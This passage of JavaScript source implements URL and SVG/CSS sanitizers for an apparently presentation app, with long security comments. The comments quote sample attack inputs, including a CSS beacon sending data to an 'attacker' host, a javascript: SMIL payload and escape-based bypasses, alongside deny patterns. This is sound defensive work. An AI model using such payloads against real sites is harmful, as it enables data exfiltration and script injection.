  try {
    // new URL()+try/catch; the modern URL.parse() (2024+, returns null instead of
    // throwing) is the eventual simplification once the runtime floor allows it.
    const parsed = new URL(trimmed, "https://placeholder.invalid");
    if (!allowedProtocols.includes(parsed.protocol)) return "";
    if (parsed.host) {
      // Authority-bearing scheme (http/https, and any future allowlisted ftp/ws/…):
      // the parser can synthesize a host from "//"/"\\" refs, so demand an explicit
      // absolute "scheme://" and return the canonical serialization — the exact
      // value validated here, not the raw input. Gating on parsed.host (not a
      // hardcoded scheme pair) auto-covers any authority scheme the allowlist gains.
      if (!/^[a-z][a-z0-9+.\-]*:\/\//i.test(trimmed)) return "";
      return parsed.href;
    }
    // Authority-less scheme (mailto:/data:/tel:): no host to smuggle via "//"/"\\",
    // and canonicalizing would corrupt legit values (mailto query encoding; the
    // data: image path is validated raw downstream). Backslashes already rejected.
    return trimmed;
  } catch (_) { return ""; }
}

// A link typed into an editor link box. People type "example.com" or
// "www.example.com"; sanitizeUrl needs an explicit scheme, so a bare domain was
// saved as empty with no feedback. Add https:// (or mailto: for a plain email
// address) when no scheme is given, then gate through sanitizeUrl as before.
// Schemeless input gets a scheme ONLY when it is a plain email address or looks
// like a real host (dotted labels, optional port, then a path/query/fragment
// with no whitespace). Anything else — free text, "a@b", "user@host/x" (would
// become https userinfo), "sms:123" (would parse as host:port), ".." — returns
// undefined, which the link box treats as "no link" (an empty box does the same).
const LINK_HOST_LABEL = "[\\p{L}\\p{N}](?:[\\p{L}\\p{N}-]{0,61}[\\p{L}\\p{N}])?";
const LINK_HOST = `(?:${LINK_HOST_LABEL}\\.)+${LINK_HOST_LABEL}`;
const LINK_BARE_EMAIL = new RegExp(`^[A-Za-z0-9.!#$%&'*+=?^_\`{|}~-]+@${LINK_HOST}$`, "u");
const LINK_BARE_HOST = new RegExp(`^${LINK_HOST}(?::\\d{1,5})?(?:[/?#]\\S*)?$`, "u");
function linkFromInput(value) {
  const t = String(value == null ? "" : value).trim();
  if (!t) return undefined;
  // "host:8080" is a host and port, not a scheme.
  if (/^[a-z][a-z0-9+.\-]*:(?!\d)/i.test(t)) return sanitizeUrl(t) || undefined;
  if (LINK_BARE_EMAIL.test(t)) return sanitizeUrl("mailto:" + t) || undefined;
  const bare = t.replace(/^\/+/, "");
  if (!LINK_BARE_HOST.test(bare)) return undefined;
  return sanitizeUrl("https://" + bare) || undefined;
}

// Open a deck-supplied URL safely — re-sanitize at the sink so a javascript:/data:/
// vbscript: link can never reach window.open even if a mutation path skipped import
// sanitization or a future runtime (e.g. desktop webview) allows those schemes.
function openExternalLink(url) {
  const safe = sanitizeUrl(url);
  if (safe) window.open(safe, "_blank", "noopener,noreferrer");
}

// SECURITY (v12.54): allowlist, not blocklist. Mirrors DOMPurify's SVG profile
// (src/tags.ts `svg` + `svgFilters`) with Vela-specific exclusions for our
// threat model (static presentation diagrams, no animation, no cross-doc
// references). Anything not in this set — including the entire HTML rawtext
// family (xmp/noembed/noscript/noframes/plaintext/listing) and any future
// surprise tag — is removed during the walk. Excluded by design (commented
// alongside each group): script/iframe/embed/object/link (XSS sinks),
// foreignObject (re-enters HTML namespace, full HTML XSS surface), use (cross-
// doc reference XSS — Cure53 #283 class), animate/animateColor/animateMotion/
// animateTransform/set/mpath/discard/cursor (SMIL attr-mutation: `<animate
// attributeName=href values=javascript:...>`), handler/listener (legacy
// scripting hooks), font-face (FOUC + URL loaders).
const SVG_ALLOWED_TAGS = new Set([
  // structural
  "svg", "g", "defs", "symbol", "switch", "view", "desc", "title", "metadata",
  "marker", "mask", "clippath", "pattern", "filter",
  // shapes
  "circle", "ellipse", "line", "path", "polygon", "polyline", "rect",
  // text/font (font/glyph/hkern/vkern + tref are deprecated but legitimate; no XSS surface)
  "text", "tspan", "textpath", "tref", "altglyph", "altglyphdef", "altglyphitem",
  "glyph", "glyphref", "font", "hkern", "vkern",
  // gradients / paints
  "lineargradient", "radialgradient", "stop",
  // filter primitives (the `fe*` family — purely declarative pixel ops)
  "feblend", "fecolormatrix", "fecomponenttransfer", "fecomposite",
  "feconvolvematrix", "fediffuselighting", "fedisplacementmap", "fedistantlight",
  "fedropshadow", "feflood", "fefunca", "fefuncb", "fefuncg", "fefuncr",
  "fegaussianblur", "feimage", "femerge", "femergenode", "femorphology",
  "feoffset", "fepointlight", "fespecularlighting", "fespotlight", "fetile",
  "feturbulence",
  // common-but-needs-care (each has explicit attribute filtering downstream)
  "a",      // href passes scheme allowlist
  "image",  // href/xlink:href pass scheme allowlist
  // SECURITY: <style> is deliberately NOT allowed. An inline <style> injected via
  // dangerouslySetInnerHTML applies DOCUMENT-GLOBAL CSS (the cascade is not scoped
  // to the SVG subtree), so deck-supplied selectors + declarations could restyle,
  // hide, relocate, or re-label the trusted application UI — i.e. redress and
  // clickjack real controls. A deck value must never alter the presentation,
  // geometry, hit-testing, or labeling of app chrome (UI-integrity invariant).
  // Legitimate deck paint needs only presentation attributes (fill="url(#id)",
  // gradients, markers), which remain allowed and validated. isSvgStyleSafe (below)
  // is retained for the inline style="" attribute and url-ref presentation
  // attributes, whose reach is element-local, not cascade-global.
]);

// SVG attributes whose value can carry a functional URL reference that the
// browser fetches automatically on render (zero-click). style="…" holds CSS;
// the rest are paint/filter/mask/marker/clip-path/cursor presentation
// attributes that accept url(…) / image-set(…) / etc. Each value is run through
// isSvgStyleSafe() so only same-document url(#fragment) survives — no external
// url(), no image-set()/image()/cross-fade()/src() string sources. (v12.59)
const SVG_URL_REF_ATTRS = new Set([
  "style", "fill", "stroke", "filter", "mask", "clip-path",
  "marker", "marker-start", "marker-mid", "marker-end", "cursor", "color-profile",
]);

// SECURITY (v13.95): ATTRIBUTE allowlist for deck SVG — the attribute side of
// SVG_ALLOWED_TAGS. Names are LOWER-CASED LOCAL names of attributes in NO
// namespace; sanitizeSvgMarkup decides on (namespaceURI, localName), never on
// the qualified name, because the qualified name is only one spelling: the
// prefix is chosen by the document, and the output is read again by an HTML
// parser (render) and by XML consumers (exports), which do not agree on what a
// prefixed name means. Anything not listed here is dropped, so an unknown or
// future attribute fails closed instead of depending on a denylist entry.
// The set is the geometry / presentation / filter-primitive vocabulary of the
// elements in SVG_ALLOWED_TAGS. Deliberately absent: every event handler,
// class / role / aria-* / tabindex / data-* (app-chrome tie-ins),
// pointer-events, src / srcset, all animation-timing attributes, and the
// navigation attributes of <a> other than href (the sanitizer itself writes a
// constant target / rel on an external link; a deck value never survives), and
// every element above the per-element attribute bound. The VALUE gates (href,
// style, url-reference attributes, reserved ids, root-blocked attributes) still
// run on the attributes this list admits — it is an additional gate, not a
// replacement.
const SVG_ALLOWED_ATTRS = new Set([
  // core / structure
  "id", "lang", "style", "href", "version", "baseprofile", "systemlanguage",
  // conditional processing (<switch> branch choice; inert tokens, no fetch)
  "requiredextensions", "requiredfeatures",
  "viewbox", "preserveaspectratio", "x", "y", "width", "height", "transform",
  "transform-origin",
  // shapes / paths
  "cx", "cy", "r", "rx", "ry", "x1", "y1", "x2", "y2", "d", "points", "pathlength",
  // paint
  "fill", "fill-opacity", "fill-rule", "stroke", "stroke-opacity", "stroke-width",
  "stroke-linecap", "stroke-linejoin", "stroke-miterlimit", "stroke-dasharray",
  "stroke-dashoffset", "paint-order", "vector-effect", "opacity", "color",
  "display", "visibility", "overflow", "cursor", "shape-rendering",
  "image-rendering", "text-rendering", "color-rendering", "color-interpolation",
  "color-interpolation-filters", "clip-path", "clip-rule", "mask", "mask-type",
  "filter", "marker", "marker-start", "marker-mid", "marker-end",
  // gradients / patterns / markers / masks / clips
  "offset", "stop-color", "stop-opacity", "gradientunits", "gradienttransform",
  "spreadmethod", "fx", "fy", "fr", "patternunits", "patterncontentunits",
  "patterntransform", "markerwidth", "markerheight", "markerunits", "refx", "refy",
  "orient", "maskunits", "maskcontentunits", "clippathunits",
  // text
  "dx", "dy", "rotate", "textlength", "lengthadjust", "startoffset", "method",
  "spacing", "side", "text-anchor", "dominant-baseline", "alignment-baseline",
  "baseline-shift", "font-family", "font-size", "font-size-adjust", "font-stretch",
  "font-style", "font-variant", "font-weight", "letter-spacing", "word-spacing",
  "text-decoration", "kerning", "direction", "unicode-bidi", "writing-mode",
  "glyph-orientation-horizontal", "glyph-orientation-vertical",
  // SVG fonts (deprecated, declarative only)
  "unicode", "glyph-name", "glyphref", "format", "arabic-form", "orientation",
  "horiz-adv-x", "horiz-origin-x", "horiz-origin-y", "vert-adv-y", "vert-origin-x",
  "vert-origin-y", "u1", "u2", "g1", "g2", "k",
  // filters and filter primitives ("type" is admitted on fe* elements only)
  "filterunits", "primitiveunits", "in", "in2", "result", "mode", "values",
  "tablevalues", "slope", "intercept", "amplitude", "exponent", "operator",
  "k1", "k2", "k3", "k4", "order", "kernelmatrix", "divisor", "bias", "targetx",
  "targety", "edgemode", "kernelunitlength", "preservealpha", "surfacescale",
  "diffuseconstant", "specularconstant", "specularexponent", "lighting-color",
  "scale", "xchannelselector", "ychannelselector", "azimuth", "elevation",
  "stddeviation", "flood-color", "flood-opacity", "radius", "z", "pointsatx",
  "pointsaty", "pointsatz", "limitingconeangle", "basefrequency", "numoctaves",
  "seed", "stitchtiles",
]);
// A URL scheme token that the browser will fetch. Used by isSvgStyleSafe below:
// the `//` reject there assumes an authority is written with its slashes, but the
// URL parser canonicalizes the SPECIAL schemes without them (`https:host/p` is
// parsed as `https://host/p` — same outbound request, no `//` anywhere in the
// source text), so scanning for `//` alone under-approximates "contains an
// absolute URL". Matches the scheme token itself, which is the part that cannot
// be spelled any other way once CSS escapes and comments are already rejected.
// data:/blob: are deliberately absent — neither fetches, and data:image is
// legitimate elsewhere under its own gate (sanitizeImageDataUri). (v13.46)
const CSS_FETCH_SCHEME = /\b(?:https?|ftps?|wss?|file)\s*:/i;

// CSS functions permitted in a deck SVG value. ALLOWLIST, for the same reason the
// property side is one: the rules around it reject the ways a URL can be SPELLED
// (scheme, //, quoted string, url() to anything but a #fragment), but a RELATIVE
// reference — image-set(a.png 1x) — is none of those and passes them all. Rather
// than name the image functions (a denylist that the next CSS revision reopens),
// admit only the functions SVG paint, text and transform values actually need;
// image-set/image/cross-fade/src/paint/element and anything not yet invented are
// then rejected because they are not on the list, not because we thought of them.
// url() stays here and is separately restricted to a #fragment below. (v13.46)
const SVG_VALUE_FNS = new Set([
  "url",
  // colour
  "rgb", "rgba", "hsl", "hsla", "hwb", "lab", "lch", "oklab", "oklch", "color",
  "color-mix", "light-dark",
  // numeric
  "calc", "min", "max", "clamp", "round", "abs", "mod", "rem",
  // transform
  "translate", "translatex", "translatey", "translatez", "translate3d",
  "scale", "scalex", "scaley", "scalez", "scale3d",
  "rotate", "rotatex", "rotatey", "rotatez", "rotate3d",
  "skew", "skewx", "skewy", "matrix", "matrix3d", "perspective",
  // filter primitives (pixel ops only — url() filters go through the url rule)
  "blur", "brightness", "contrast", "drop-shadow", "grayscale", "hue-rotate",
  "invert", "opacity", "saturate", "sepia",
  // geometry
  "path", "polygon", "circle", "ellipse", "inset", "rect", "xywh",
]);

// CSS properties permitted in a deck SVG's inline style="" attribute. ALLOWLIST,
// because the alternative — enumerating the properties that are dangerous — is a
// bet that no CSS property we forgot can fetch a resource or escape its box, and
// that bet has to be re-won with every CSS spec revision. Only SVG paint and text
// presentation properties are listed; the whole image-loading family
// (background/background-image, mask-image, border-image, list-style-image,
// cursor's image form, offset-path, shape-outside, content …) is absent BY
// CONSTRUCTION rather than by a named reject, so a property nobody thought of is
// rejected by default.
//
// THIS LIST IS LOAD-BEARING FOR MORE THAN EXTERNAL URLS. isSvgStyleSafe rejects
// an external authority, but a RELATIVE reference ("a.png", no scheme, no //, no
// quote) is not a URL by its lexical rules and passes. Nothing fetches it today
// only because no property here accepts an image. Adding one would reopen a fetch
// channel that the value filter cannot close — so an image-accepting property
// must never be added to this set.
//
// Positioning (position/inset/z-index) stays out: it escapes the render sink's
// overflow:hidden and can overlay trusted app chrome (UI-redress invariant); it
// is also rejected by isSvgStyleSafe's own denylist, so this is belt and braces.
// transform-family IS included, deliberately: SVG geometry has an equivalent
// `transform` ATTRIBUTE that this path passes through untouched, so rejecting
// only the CSS spelling denied real exported diagrams their layout while buying
// nothing. Verified in-browser: neither spelling escapes the clipped sink, and
// unlike position it cannot leave an overflow:hidden ancestor at all.
// The reference paints below (fill/mask/filter/marker/clip-path) are additionally
// value-restricted to url(#fragment) by isSvgStyleSafe. (v13.46)
const SVG_STYLE_PROPS = new Set([
  // paint
  "fill", "fill-opacity", "fill-rule", "stroke", "stroke-opacity", "stroke-width",
  "stroke-linecap", "stroke-linejoin", "stroke-miterlimit", "stroke-dasharray",
  "stroke-dashoffset", "paint-order", "vector-effect", "opacity", "color",
  "stop-color", "stop-opacity", "flood-color", "flood-opacity", "lighting-color",
  "color-interpolation", "color-interpolation-filters", "shape-rendering",
  "image-rendering", "text-rendering", "color-rendering", "mix-blend-mode",
  "isolation", "mask-type", "enable-background",
  // background-COLOR only: it paints a colour and cannot reference an image. The
  // `background` shorthand and background-image stay out — see the note above.
  "background-color",
  // same-document reference paints (value guard restricts these to url(#frag))
  "marker", "marker-start", "marker-mid", "marker-end",
  "clip-path", "clip-rule", "mask", "filter",
  // text
  "font", "font-family", "font-size", "font-size-adjust", "font-stretch",
  "font-style", "font-variant", "font-variant-numeric", "font-feature-settings",
  "font-kerning", "font-weight", "letter-spacing", "line-height", "word-spacing",
  "text-anchor", "text-decoration", "text-decoration-color",
  "text-decoration-line", "text-decoration-style", "text-overflow",
  "text-shadow", "text-transform",
  "dominant-baseline", "alignment-baseline", "baseline-shift", "direction",
  "unicode-bidi", "writing-mode", "white-space", "word-break", "overflow-wrap",
  "kerning", "glyph-orientation-horizontal", "glyph-orientation-vertical",
  // SVG2 geometry properties (the CSS spelling of the geometry ATTRIBUTES this
  // path already passes through untouched). Inert: they size and place a shape
  // WITHIN its <svg> viewport, which clips them — viewport units, the one way to
  // size against the window instead, are rejected by the value filter.
  // (`d` is deliberately absent: its only useful value form is path("…"), which
  // the value filter rejects as a quoted function argument, so listing it would
  // be a dead entry implying support that does not exist.)
  "x", "y", "width", "height", "r", "cx", "cy", "rx", "ry",
  "max-width", "min-width", "max-height", "min-height",
  // Geometry/layout spellings third-party exporters emit on the root <svg>.
  // `overflow` is deliberately NOT here, and the earlier claim that the render
  // sinks are themselves overflow:hidden was wrong: the svg-block sink is not
  // clipped in its own right, it inherits the slide's clip. overflow:visible on an
  // <svg> overrides the UA rule that clips a viewport to its bounds, which lets a
  // negative-geometry or translated child paint and hit-test over sibling blocks
  // and the branding layer. Verified in-browser. It is stripped from <svg> in the
  // attribute walk too, since the presentation-attribute spelling does the same
  // thing; it stays allowed on <marker>, where overflow="visible" is the ordinary
  // way to draw an arrowhead that exceeds its marker viewport.
  "transform", "transform-origin", "transform-box",
  // element-local visibility / hit-testing (cannot affect anything outside the
  // deck subtree). cursor's url() form is value-restricted to url(#frag) like the
  // other reference paints; listing it also keeps this consistent with the
  // cursor="" presentation attribute, which SVG_URL_REF_ATTRS already admits.
  "display", "visibility", "cursor",
]);

// Properties that must not be applied to an <svg> ELEMENT. The outer <svg> IS the
// deck's containment boundary — the viewport clip that keeps every inner element
// inside the block — so a property applied to THAT element takes effect outside
// the clip it establishes: `transform` relocates the whole box AND its hit-testing
// over sibling blocks and the branding layer while painting nothing (an invisible
// click interceptor — the classic redress shape), a `filter` region is explicitly
// not limited to the border box so a large filterUnits region repaints the slide,
// and `overflow` removes the clip outright. Verified in-browser, in both the CSS
// and presentation-attribute spellings.
//
// Inner elements keep all of these and need them: <g transform="…"> is how every
// real diagram is built, and an inner filter/overflow is bounded by this same
// viewport. The rule is therefore about WHERE the property sits, not what it is —
// which is why it cannot live in SVG_STYLE_PROPS, a per-value gate with no
// knowledge of the element. (v13.46)
const SVG_ROOT_BLOCKED = new Set(["transform", "transform-origin", "transform-box", "filter", "overflow"]);

// SVG CSS-value filter for the inline style="" attribute and url-ref
// presentation attributes (fill/stroke/filter/mask/clip-path/marker/cursor).
// The <style> ELEMENT is no longer allowed (see SVG_ALLOWED_TAGS) — a
// document-global stylesheet is dropped outright, not filtered — so this guards
// only element-local CSS values. The threat here: a value like
// background:url("https://attacker/?d=...") or image-set("https://…") fires an
// outbound GET on render — a zero-click exfil beacon with no CSP backstop inside
// the artifact srcdoc. We allow url(#fragment) (SVG paint servers, markers,
// gradients, clip-paths) and reject everything else that can hit the network or
// use legacy code-execution constructs. CSS \XX escape
// sequences can decode "url" / "@import" past a literal-token regex
// (e.g. \75rl(…) → url(…)), so we conservatively reject any backslash.
// Also reject any '<' or ']]>' — defense-in-depth against rawtext-breakout
// payloads slipped through child node types (CDATA/comment/PI), see v12.52.
function isSvgStyleSafe(css) {
  if (typeof css !== "string" || css.length > 5000) return false;
  // LINEAR-TIME scanners (v13.96). Each one gives the same result as the regex
  // it replaced; the regex form restarted its scan at each character of a long
  // run, so the work grew with the square of the run length. They are nested
  // here so that this function stays self-contained.
  // tests/test_sanitizer_robustness.cjs compares old and new on random input.
  //
  // fnCalls: each `name(` in the CSS, in source order. `name` starts at the
  // first letter of a [\w-] run and ends at the end of the run; `quoted` is true
  // when a quote follows the paren. Same matches as
  //   /[a-z][\w-]*(?=\s*\()/gi      (all names)
  //   /[a-z][\w-]*\s*\(\s*['"]/gi   (names where quoted is true)
  // One regex match for each whole run, so each character is read a fixed
  // number of times.
  const cssFunctionCalls = () => {
    const calls = [];
    const run = /[\w-]+/g;
    const tail = /\s*\(\s*(['"])?/y;
    let m;
    while ((m = run.exec(css))) {
      const name = m[0].replace(/^[^a-zA-Z]+/, "");
      if (!name) continue;
      tail.lastIndex = run.lastIndex;
      const t = tail.exec(css);
      if (t) calls.push({ name, quoted: !!t[1] });
    }
    return calls;
  };
  // Same result as /\b[\d.]+(?:vw|vh|...|cqb)\b/i.test(css). For each whole
  // [\d.] run that a unit follows, the old regex needed a word boundary
  // somewhere in the run: at its start, or between a digit and a dot.
  const cssHasViewportUnit = () => {
    const run = /[\d.]+/g;
    const unit = /(?:vw|vh|vmin|vmax|vi|vb|dvw|dvh|dvi|dvb|svw|svh|lvw|lvh|cqw|cqh|cqi|cqb)\b/iy;
    let m;
    while ((m = run.exec(css))) {
      unit.lastIndex = run.lastIndex;
      if (!unit.test(css)) continue;
      const r = m[0];
      const hasDot = r.indexOf(".") !== -1;
      if (hasDot && /\d/.test(r)) return true;
      const prevIsWord = m.index > 0 && /\w/.test(css[m.index - 1]);
      if (prevIsWord === hasDot) return true;
    }
    return false;
  };
  if (css.indexOf("\\") !== -1) return false;
  if (css.indexOf("<") !== -1) return false;
  if (css.indexOf("]]>") !== -1) return false;
  // Reject any CSS comment. CSS permits a comment (not just whitespace) as a token
  // separator between a function name and its '('/quoted argument; the fnStr/url()
  // checks below assume only whitespace, so a comment could split the token and let
  // a string-source URL through — a zero-click exfil beacon on render. Legit Vela
  // paint CSS never needs comments; reject outright, mirroring the backslash reject
  // above. (Pairs with the same reject in STYLE_VALUE_REJECT.)
  if (css.indexOf("/*") !== -1) return false;
  // Reject CSS custom properties (the `--name` store) and var() (the load). Every
  // token-level check in this function inspects the DECLARED text, but a custom
  // property is an untyped token bag whose contents are substituted into another
  // declaration at computed-value time — after all of those checks have run. So a
  // URL parked in a custom property as a plain string, then pulled into an
  // image-accepting function by var(), reaches the network without ever presenting
  // the adjacency (function-name + quote) or url( shapes those checks look for:
  // indirection defeats any purely lexical filter. Legit deck paint CSS never
  // needs either half; reject both, so neither store nor load alone reopens it.
  // The store is matched as a DECLARATION (start of the value, or after a `;`),
  // not as a bare `--` anywhere: a custom property can only be introduced in that
  // position, while `--` occurs innocently inside same-document fragment ids
  // (url(#grad--blue)) that this filter must keep. Comments are already rejected
  // above, so nothing but whitespace can sit between the `;` and the name.
  if (/(?:^|;)\s*--/.test(css)) return false;
  // The load half is the whole SUBSTITUTION family, not var() alone. attr() reads
  // a DOM attribute this sanitizer preserves verbatim, and env() reads a UA value;
  // both are resolved at the same late stage as var(), so each is an equally good
  // way to re-assemble a value out of pieces no lexical rule here ever sees.
  // Naming the family rather than the one function that shipped a bug: any future
  // CSS substitution primitive belongs on this line.
  if (/(?:var|attr|env)\s*\(/i.test(css)) return false;
  if (/expression\s*\(|behavior\s*:|-moz-binding/i.test(css)) return false;
  // Reject any at-rule outright: @import pulls an external sheet and @font-face
  // (with unicode-range) is a per-character font-exfil beacon. Legit Vela paint
  // CSS never needs one. (Supersedes the prior @import-only reject.)
  if (css.indexOf("@") !== -1) return false;
  // Reject any absolute or scheme-relative URL authority. Mirrors STYLE_VALUE_REJECT's
  // `://` guard (which this filter previously lacked) and also catches scheme-relative
  // `//host`. Legit paint CSS (colors, url(#frag), sizes) never contains `//`.
  if (css.indexOf("//") !== -1) return false;
  // …and the same reject for an authority written WITHOUT its slashes: for the
  // special schemes the URL parser canonicalizes `https:host/p` to `https://host/p`,
  // so the `//` scan above is not by itself a complete "contains an absolute URL"
  // test. See CSS_FETCH_SCHEME.
  if (CSS_FETCH_SCHEME.test(css)) return false;
  // Every url() must be a same-document #fragment paint reference (url(#grad)).
  // Match the OPENING url( token and require its first meaningful char (past an
  // optional quote and whitespace) to be '#'. Crucially this does NOT depend on a
  // closing ')': per CSS Syntax L3 §4.3.6 the tokenizer consumes an unterminated
  // `url(https://host` to end-of-input and still emits a valid, fetchable
  // <url-token>, so the prior paren-balanced /url\(...\)/ match missed BOTH the
  // bare and the quoted unterminated forms. An empty url()/url( ) fetches nothing
  // and stays allowed.
  if (/url\s*\(['"\s]*[^#'"\s]/i.test(css)) return false;
  // v12.59: reject any non-url() CSS function fed a string literal. image-set()/
  // image()/cross-fade()/src() (and any future image-ish function) take a bare
  // "https://…" string with NO url() token, so the url() check above misses them
  // — a zero-click outbound GET (CSS-exfil beacon) on render. This shape
  // (function-name + quote) is only ever a URL-by-string in CSS values:
  // rgb()/calc()/var()/translate() never take strings, and font-family:"X" is a
  // bare value, not a call. url(…) is the sole legitimate string-taking function
  // and is already validated to be a #fragment above. Function-name-agnostic, so
  // functions that don't exist yet cannot reopen this. Closes the residual
  // image-set() bypass of the v12.53 url() exfil fix.
  const fnCalls = cssFunctionCalls();
  if (fnCalls.some((f) => f.quoted && f.name.toLowerCase() !== "url")) return false;
  // Function ALLOWLIST (see SVG_VALUE_FNS). The rules above reject the ways a URL
  // can be SPELLED; this rejects the functions that can DEREFERENCE one. Without
  // it a relative reference — no scheme, no //, no quote, no url() token — is
  // invisible to every check here, and only the property allowlist keeps it from
  // being fetched. Two independent gates instead of one, so neither has to be
  // perfect. Escapes and comments are already rejected, so a function token cannot
  // be obfuscated past this scan.
  if (fnCalls.some((f) => !SVG_VALUE_FNS.has(f.name.toLowerCase()))) return false;
  // UI-integrity: reject CSS layout/positioning properties. SVG paint via inline
  // style is fine (fill/stroke/opacity/stroke-width/…), but position/inset/z-index/
  // pointer-events let a deck element ESCAPE its container and overlay, hide, or
  // clickjack the trusted app UI — the render sinks in the study-notes / teacher
  // diagram panels are NOT inside a transform+overflow-hidden containing block, so a
  // fixed-positioned SVG element reaches whole-app chrome. This mirrors the exclusion
  // SAFE_STYLE_KEYS already enforces for block.style; the SVG inline-style path (and
  // the presentation-attr values that share this filter) must consult the same bar.
  if (/(?:^|[;{}\s])(?:position|top|left|right|bottom|inset(?:-block|-inline)?(?:-start|-end)?|z-index|pointer-events)\s*:/i.test(css)) return false;
  // Viewport-relative sizing is itself an overlay primitive (a 100vw×100vh element);
  // legit SVG paint never needs it.
  if (cssHasViewportUnit()) return false;
  return true;
}

// Gate for the inline style="" ATTRIBUTE specifically: isSvgStyleSafe judges a
// CSS *value*, which is the right shape for the url-ref presentation attributes
// (fill/stroke/filter/…) that carry one bare value — but style="" is a whole
// DECLARATION LIST, where the attacker also chooses the properties. Judging only
// the values there leaves the property side ungoverned, and it is the property
// that decides whether a value is painted or FETCHED. So parse the declarations
// and require every property to be in SVG_STYLE_PROPS: allowlist over the
// structural half (§ "allowlist, never denylist"), value filter over the other.
// Both must pass — this is an additional gate, never a replacement.
//
// FAIL CLOSED: the whole attribute is rejected if any declaration is unparsable
// or carries an unknown property; nothing is silently filtered out and kept.
// Splitting on ';' is exact enough here precisely because the value filter ran
// first — escapes, comments and '<' are already gone — and where it is not (a ';'
// inside a quoted string or a url()), the split yields a fragment with no
// property and the attribute is rejected, which is the safe direction. (v13.46)
function isSvgInlineStyleSafe(css, tag) {
  if (!isSvgStyleSafe(css)) return false;
  for (const decl of css.split(";")) {
    const d = decl.trim();
    if (!d) continue;
    const i = d.indexOf(":");
    if (i <= 0) return false;
    const prop = d.slice(0, i).trim().toLowerCase();
    if (!SVG_STYLE_PROPS.has(prop)) return false;
    // …and on the boundary element itself, not even an allowlisted property may
    // be one that acts outside the clip that element establishes.
    if (tag === "svg" && SVG_ROOT_BLOCKED.has(prop)) return false;
  }
  return true;
}

function sanitizeSvgMarkup(raw) {
  if (typeof raw !== "string") return "";
  try {
    const SVG_NS = "http://www.w3.org/2000/svg";
    const XLINK_NS = "http://www.w3.org/1999/xlink";
    const XML_NS = "http://www.w3.org/XML/1998/namespace";
    const XMLNS_NS = "http://www.w3.org/2000/xmlns/";
    // SECURITY (v13.95): WORK BOUNDS, so that sanitizing costs time in proportion
    // to the input and one hostile string cannot hold the main thread. The svg
    // block and the lane diagram are sliced by their callers; the data-URI image
    // path (sanitizeImageDataUri) is not, so the bounds live here and hold for
    // every caller. All three FAIL CLOSED (§3.3: a guard drops, it never skips).
    // Sized against real content: the largest SVG in this repository has about
    // 2,000 characters, 27 elements and 21 attributes on one element; these
    // limits leave a wide margin for exported illustrations and logos.
    //  - MAX_CHARS: longer markup is rejected before it is parsed;
    //  - MAX_ELEMENTS: the walk stops and rejects the whole markup;
    //  - MAX_ATTRS: an element with more attributes is dropped with its subtree
    //    BEFORE any per-attribute work. Removal from a live attribute map costs
    //    time in proportion to the size of the map, so without this bound the
    //    attribute pass is quadratic in the attribute count of one element.
    //    A copy of, or a loop over, a live attribute map has the same cost, so
    //    the test is on `attributes.length`, before either. The output checks
    //    below only see elements that passed it;
    //  - MAX_NS_WORK: the XML parser does work for every element in proportion
    //    to the namespace declarations in scope, before the walk sees a node.
    //    Only the text can bound that: (declarations) x (tag starts), both
    //    counted from the raw string, is an upper limit of that product.
    //    Ordinary files have about ten declarations, or one per referencing
    //    element, and stay far below the limit.
    // PROPERTY: the output always passes these bounds as input, because the app
    // sanitizes again on storage reload and on render, and content that passed
    // once must not be lost later. The sanitizer can add text (escapes, the
    // default declaration, the XLink declaration, the two link constants), so:
    //  - the two text bounds (overTextBounds) are tested on the OUTPUT too,
    //    before the output checks parse it, and an output above them is
    //    rejected. No later step runs on text above MAX_CHARS;
    //  - MAX_ATTRS does not count what the sanitizer itself can add to an
    //    element: namespace declarations and the two link constants
    //    (MAX_ATTRS_OWN of them at most);
    //  - the wrapper element counts toward MAX_ELEMENTS when it is emitted.
    const MAX_CHARS = 1000000, MAX_ELEMENTS = 50000, MAX_ATTRS = 64, MAX_ATTRS_OWN = 4, MAX_NS_WORK = 1000000;
    const overTextBounds = (str) => str.length > MAX_CHARS
      || (str.split("xmlns").length - 1) * (str.split("<").length - 1) > MAX_NS_WORK;
    if (overTextBounds(raw)) return "";

    // (Nested, like the output checks below, so the sanitizer stays self-contained.)
    // The decision on ONE attribute of a deck SVG element, taken on its namespace
    // and local name. Shared by the sanitizing walk and by the output check in
    // sanitizeSvgMarkup so the two cannot drift. Returns the lower-cased local name
    // under which the value gates must judge the attribute ("href" for an XLink
    // href too), or "" when the attribute must be dropped, or "ns" for a permitted
    // namespace attribute that carries no value to gate, or "nav" for one of the
    // two navigation constants of <a>.
    //  - no namespace: the name must be in SVG_ALLOWED_ATTRS. The one exception
    //    is <a target="_blank"> / <a rel="noopener noreferrer">, with exactly
    //    these values: the walk writes them on an external link so a click
    //    opens a new tab instead of replacing the app page. The walk removes
    //    every deck-supplied target / rel first, so only its own constants can
    //    be in the output, and the output check accepts nothing else;
    //  - XLink: only href — an XLink href is a real reference whatever prefix the
    //    document bound to that namespace;
    //  - xml: only space / lang (never base, which re-aims relative references);
    //  - xmlns: only the default SVG declaration and the standard xlink binding —
    //    a custom binding is how a prefix alias is made, and a foreign vocabulary
    //    has no use in a diagram;
    //  - any other namespace: dropped.
    function svgAttrKind(a, tag) {
      const ns = a.namespaceURI, local = a.localName || "", name = local.toLowerCase();
      if (ns === null) {
        if (tag === "a" && ((local === "target" && a.value === "_blank") || (local === "rel" && a.value === "noopener noreferrer"))) return "nav";
        if (!SVG_ALLOWED_ATTRS.has(name) && !(name === "type" && tag.startsWith("fe"))) return "";
        return name;
      }
      if (ns === XLINK_NS) return name === "href" ? "href" : "";
      if (ns === XML_NS) return a.prefix === "xml" && (local === "space" || local === "lang") ? "ns" : "";
      if (ns === XMLNS_NS) {
        if (a.name === "xmlns" && a.value === SVG_NS) return "ns";
        if (a.name === "xmlns:xlink" && a.value === XLINK_NS) return "ns";
      }
      return "";
    }
    // Output-side mutation-XSS backstop (nested so the whole sanitizer stays
    // self-contained). The sanitized string is about to be handed to
    // dangerouslySetInnerHTML, which re-parses it in HTML mode. Re-parse it here
    // the SAME way and reject the whole payload if the HTML interpretation
    // exposes a <script> or any event-handler attribute — i.e. the SVG→HTML
    // crossing turned inert markup live. This INDEPENDENT net fails closed even
    // if a node-level filter below is bypassed by a future edit or an unknown
    // parser quirk, so no single missed element reaches the sink live. (v13.19)
    const outputIsClean = (str) => {
      if (!str) return true;
      const d = new DOMParser().parseFromString(`<div>${str}</div>`, "text/html");
      for (const el of d.querySelectorAll("*")) {
        if ((el.localName || "").toLowerCase() === "script") return false;
        for (const a of el.attributes) {
          if (a.name.toLowerCase().startsWith("on")) return false;
        }
      }
      return true;
    };
